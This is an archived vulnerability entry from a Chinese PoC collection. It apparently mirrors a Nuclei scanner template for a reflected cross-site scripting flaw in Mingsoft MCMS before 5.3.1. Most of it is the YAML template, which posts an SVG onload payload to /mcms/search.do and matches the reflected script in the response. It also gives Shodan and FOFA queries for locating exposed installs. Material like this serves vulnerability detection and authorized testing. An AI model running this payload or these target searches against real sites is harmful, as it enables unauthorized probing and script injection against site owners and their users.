---
title: 'mcms-search-xss: Mingsoft MCMS < 5.3.1 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: mingsoft
product: Mingsoft MCMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/mcms-search-xss.yaml
biupoc_url: https://poc.biu.life/ti/Gix3f5H_xzrBVxDkEiV6lGOPgSMffdlkFbt9Uef-5OufQt30K3q3NBWm8vKjVVKKcKvl6MmasgVfAy__hvrfwu94mzYnadTarX_QPvodCZUQPujy
references:
- https://github.com/advisories/GHSA-rxvj-5mv6-j5mc
- https://vuldb.com/vuln/215112
- https://pentest-tools.com/vulnerabilities-exploits/mingsoft-mcms-531-cross-site-scripting_25818
- https://cve.imfht.com/detail/CVE-2023-3990?lang=en
- https://app.opencve.io/cve/?vendor=mingsoft&product=mcms
- https://scanrepeat.com/vulnerability-database/mcms-cross-site-scripting
- https://www.kevinrisk.com/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
---

# mcms-search-xss: Mingsoft MCMS < 5.3.1 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Gix3f5H_xzrBVxDkEiV6lGOPgSMffdlkFbt9Uef-5OufQt30K3q3NBWm8vKjVVKKcKvl6MmasgVfAy__hvrfwu94mzYnadTarX_QPvodCZUQPujy) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Mingsoft MCMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A vulnerability classified as problematic has been found in Mingsoft MCMS up to 5.3.1. This affects an unknown part of the file search.do of the component HTTP POST Request Handler.

## PoC

```yaml
id: mcms-search-xss

info:
  name: Mingsoft MCMS < 5.3.1 - Cross-Site Scripting
  author: ritikchaddha
  severity: medium
  description: |
    A vulnerability classified as problematic has been found in Mingsoft MCMS up to 5.3.1. This affects an unknown part of the file search.do of the component HTTP POST Request Handler.
  impact: |
    Successful exploitation could lead to unauthorized access to sensitive data.
  remediation: |
    We recommend that you update to the latest version 5.4 or above.
  reference:
    - https://gitee.com/mingSoft/MCMS/issues/I5MT8Y
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-79,CWE-83
    epss-score: 0.00345
    epss-percentile: 0.6789
    cpe: cpe:2.3:a:mingsoft:mcms:*:*:*:*:*:*:*:*
  metadata:
    max-request: 2
    vendor: mingsoft
    product: mcms
    shodan-query: http.favicon.hash:1464851260
    fofa-query: icon_hash="1464851260"
  tags: mingsoft,mcms,xss,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        words:
          - "mingsoft.net"
        internal: true

  - raw:
      - |
        POST /mcms/search.do HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        content_title=1"><sVg/Onload=alert`document.domain`></p>

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "><sVg/Onload=alert`document.domain`>"

      - type: word
        part: content_type
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100fd8eba93a09adcb96f4382ee81130eec15e2e624a87cce53368b3fc9b3ae65ba022100fdbd4f6f0fdd589143e1a514867867bd4842f7fc9595d25577a27edbfe839cb8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_mcms-search-xss-mingsoft-mcms-5-3-1-cross-site-scripting.yaml`](../../pocs/2025/2025_mcms-search-xss-mingsoft-mcms-5-3-1-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/mcms-search-xss.yaml
- https://github.com/advisories/GHSA-rxvj-5mv6-j5mc
- https://vuldb.com/vuln/215112
- https://pentest-tools.com/vulnerabilities-exploits/mingsoft-mcms-531-cross-site-scripting_25818
- https://cve.imfht.com/detail/CVE-2023-3990?lang=en
- https://app.opencve.io/cve/?vendor=mingsoft&product=mcms
- https://scanrepeat.com/vulnerability-database/mcms-cross-site-scripting
- https://www.kevinrisk.com/
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
